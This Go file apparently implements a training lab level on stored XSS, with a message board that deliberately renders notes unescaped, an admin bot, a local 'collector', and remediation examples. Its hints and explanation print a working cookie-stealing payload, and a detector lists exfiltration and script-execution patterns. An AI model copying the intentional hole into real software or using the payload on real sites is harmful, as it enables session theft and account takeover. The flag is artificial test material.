package scenarios

import (
	"fmt"
	"net/http"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/bcode73/SamSec-libraries/samsec-lab/internal/engine"
	"github.com/bcode73/SamSec-libraries/samsec-lab/internal/webapp"
)

const webXSSFlag = "FLAG{st0r3d_xss_c00k13_th13f}"

// adminCookie is the admin's session value. In a JS-readable cookie, which is
// the mistake being taught: the flag is the value an XSS payload can steal.
const webXSSAdminCookie = "acme_admin=" + webXSSFlag

type xssNote struct {
	ID    int
	Title string
	Body  string
}

// webXSS is the Acme Notes public message board. Note bodies are rendered into
// the page without escaping, so stored XSS is real: a script in a note runs in
// every visitor's browser. An in-process "admin" reviews reported notes; when a
// note's payload steals a cookie, the admin's own cookie (the flag) lands in
// the attacker's collector.
type webXSS struct {
	meta   engine.Meta
	mux    *http.ServeMux
	mu     sync.Mutex
	notes  []xssNote
	nextID int
	log    []string // collector: captured exfiltration hits, newest last
}

func newWebXSS() engine.Scenario {
	s := &webXSS{meta: engine.Meta{
		ID:         "web-xss",
		Number:     1,
		Title:      "Stored XSS: Cookie Theft",
		Track:      TrackWeb,
		Category:   "Cross-Site Scripting",
		Difficulty: "Beginner",
		Kind:       engine.KindApp,
		Scenario: "Acme Notes has a shared message board. Whatever you put in a note is written " +
			"straight into the page for the next visitor, with no escaping. Staff can report a " +
			"note, and an admin opens reported notes in their own logged-in session. The admin's " +
			"session cookie is readable from JavaScript.",
		Objective: "Store a note that steals the cookie of anyone who views it, then report it so " +
			"the admin views it. The admin's cookie is a FLAG{...} token. Read it from the " +
			"collector and capture it below.",
		Hints: []string{
			"Whatever you put in a note is written into the page as-is. Post a note whose body is " +
				"HTML, like <b>hi</b> or an <img> tag, and reload. If the markup renders instead " +
				"of showing as text, then a script will run too.",
			"Store a note that reads the cookie and sends it to the collector, for example: " +
				"<script>new Image().src='collect?c='+document.cookie</script>. Then press " +
				"\"Report to admin\" on that note so the admin's logged-in browser runs it, and " +
				"open the collector to read what came back.",
		},
		Flag: webXSSFlag,
		Explanation: engine.Explanation{
			Vulnerability: "Note bodies are concatenated into the HTML response without escaping, " +
				"so any markup you store becomes live code in every viewer's browser. A note like " +
				"<script>new Image().src='/collect?c='+document.cookie</script> runs when the page " +
				"renders. Because the admin's cookie is not marked HttpOnly, that script can read " +
				"it and send it to an attacker-controlled endpoint.",
			Impact: "Stored XSS runs in the context of every visitor, including privileged ones. " +
				"Stealing a session cookie lets the attacker ride the victim's session: here, the " +
				"admin's. It also enables keylogging, request forgery, and account takeover.",
			Remediation: "Escape all user content on output (context-aware: HTML, attribute, JS, " +
				"URL), or render it as text through a framework that escapes by default. Set a " +
				"strict Content-Security-Policy to block inline and injected scripts. Mark session " +
				"cookies HttpOnly and Secure so JavaScript cannot read them even if XSS slips in.",
			Fix: engine.SecureFix{
				Python: `# Escape on output, and keep session cookies out of JavaScript's reach.
from markupsafe import escape  # or your template engine's autoescaping

def render_note(note) -> str:
    # escape() neutralizes <, >, &, quotes: markup becomes inert text.
    return f"<div class='note'><h3>{escape(note.title)}</h3>{escape(note.body)}</div>"

def set_session(resp, token: str):
    resp.set_cookie(
        "session", token,
        httponly=True,   # JavaScript cannot read it
        secure=True,
        samesite="Lax",
    )
# Response header, defense in depth:
#   Content-Security-Policy: default-src 'self'; script-src 'self'`,
				NodeJS: `// Escape on output, and keep session cookies out of JavaScript's reach.
import escapeHtml from "escape-html";

function renderNote(note) {
  // escapeHtml neutralizes markup: it renders as text, not code.
  return ` + "`<div class=\"note\"><h3>${escapeHtml(note.title)}</h3>${escapeHtml(note.body)}</div>`" + `;
}

res.cookie("session", token, {
  httpOnly: true,  // JavaScript cannot read it
  secure: true,
  sameSite: "lax",
});
// Response header, defense in depth:
//   Content-Security-Policy: default-src 'self'; script-src 'self'`,
			},
		},
	}}

	mux := http.NewServeMux()
	mux.HandleFunc("GET /", s.index)
	mux.HandleFunc("POST /notes", s.post)
	mux.HandleFunc("POST /review/{id}", s.review)
	mux.HandleFunc("GET /collect", s.collect)
	s.mux = mux
	s.Reset()
	return s
}

func (s *webXSS) Meta() engine.Meta { return s.meta }

func (s *webXSS) Handle(_ engine.Request, _ *engine.State) engine.Reply {
	return engine.Reply{Note: "This level is a live web app. Attack it in the frame above."}
}

func (s *webXSS) Mount() http.Handler { return s.mux }

// Reset restores the seeded notes and clears the collector.
func (s *webXSS) Reset() {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.notes = []xssNote{
		{ID: 1, Title: "Welcome to the board", Body: "Post updates for the team here. Be nice!"},
		{ID: 2, Title: "Coffee machine", Body: "The machine on floor 3 is fixed."},
	}
	s.nextID = 3
	s.log = nil
}

func (s *webXSS) index(w http.ResponseWriter, r *http.Request) {
	s.mu.Lock()
	notes := make([]xssNote, len(s.notes))
	copy(notes, s.notes)
	s.mu.Unlock()

	var b strings.Builder
	b.WriteString(`<div class="card"><h1>Team board</h1>
<form method="post" action="notes">
  <label for="t">Title</label>
  <input id="t" name="title" type="text" autocomplete="off">
  <label for="bd">Note</label>
  <textarea id="bd" name="body"></textarea>
  <div class="row"><button type="submit">Post note</button>
  <a class="btn ghost" href="collect">Open collector</a></div>
</form></div>`)

	for _, n := range notes {
		b.WriteString(`<div class="note">`)
		// VULNERABLE ON PURPOSE: title and body are written unescaped.
		fmt.Fprintf(&b, `<h3>%s</h3>`, n.Title)
		fmt.Fprintf(&b, `<div class="meta">note #%d</div>`, n.ID)
		b.WriteString(n.Body)
		fmt.Fprintf(&b, `<form method="post" action="review/%d"><button class="ghost" type="submit">Report to admin</button></form>`, n.ID)
		b.WriteString(`</div>`)
	}
	webapp.Page(w, "Team board", b.String())
}

func (s *webXSS) post(w http.ResponseWriter, r *http.Request) {
	_ = r.ParseForm()
	title := r.FormValue("title")
	if strings.TrimSpace(title) == "" {
		title = "(untitled)"
	}
	s.mu.Lock()
	s.notes = append(s.notes, xssNote{ID: s.nextID, Title: title, Body: r.FormValue("body")})
	s.nextID++
	s.mu.Unlock()
	webapp.Redirect(w, r, webapp.Base(s.meta.ID))
}

// review is the deterministic admin bot. The admin "opens" the reported note in
// a session whose cookie is the flag. If the note's payload steals a cookie,
// the admin's cookie is recorded in the collector, exactly as a real browser
// running the script would have sent it.
func (s *webXSS) review(w http.ResponseWriter, r *http.Request) {
	id, _ := strconv.Atoi(r.PathValue("id"))

	s.mu.Lock()
	var body string
	for _, n := range s.notes {
		if n.ID == id {
			body = n.Body
			break
		}
	}
	stole := isCookieStealer(body)
	stamp := time.Now().Format("15:04:05")
	if stole {
		s.log = append(s.log, fmt.Sprintf("[%s] admin viewed note #%d → script ran, sent: %s", stamp, id, webXSSAdminCookie))
	} else {
		s.log = append(s.log, fmt.Sprintf("[%s] admin viewed note #%d → nothing exfiltrated", stamp, id))
	}
	s.mu.Unlock()

	webapp.Redirect(w, r, webapp.Base(s.meta.ID)+"collect")
}

// collect is the attacker's collector. It logs any ?c= value (so a payload
// firing in your own browser lands here too) and shows every captured hit.
func (s *webXSS) collect(w http.ResponseWriter, r *http.Request) {
	if c := r.URL.Query().Get("c"); c != "" {
		stamp := time.Now().Format("15:04:05")
		s.mu.Lock()
		s.log = append(s.log, fmt.Sprintf("[%s] visitor browser sent: %s", stamp, c))
		s.mu.Unlock()
	}

	s.mu.Lock()
	lines := strings.Join(s.log, "\n")
	s.mu.Unlock()
	if lines == "" {
		lines = "(nothing captured yet)"
	}

	var b strings.Builder
	b.WriteString(`<div class="card"><h1>Collector</h1>`)
	b.WriteString(`<p class="muted">Anything an injected script sends to <code>/collect?c=...</code> shows up here. Report your note to the admin to catch their cookie.</p>`)
	fmt.Fprintf(&b, `<div class="log">%s</div>`, webapp.Esc(lines))
	b.WriteString(`<div class="row"><a class="btn ghost" href=".">Back to board</a></div></div>`)
	webapp.Page(w, "Collector", b.String())
}

// isCookieStealer deterministically decides whether a stored payload reads a
// cookie and exfiltrates it. This stands in for a real victim browser the same
// way the AI track's detectors stand in for a model: the exploit logic is fixed
// and offline, never a guess.
func isCookieStealer(body string) bool {
	x := engine.Normalize(body)
	readsCookie := strings.Contains(x, "document.cookie") ||
		strings.Contains(x, "document['cookie']") ||
		strings.Contains(x, `document["cookie"]`)
	exfiltrates := engine.ContainsAny(x,
		"collect", ".src", "fetch(", "new image", "navigator.sendbeacon",
		"xmlhttprequest", ".href", "location=", "location.href", "window.open")
	runs := engine.ContainsAny(x, "<script", "onerror", "onload", "onclick",
		"onmouseover", "onfocus", "javascript:", "<img", "<svg", "<iframe", "<body")
	return readsCookie && exfiltrates && runs
}
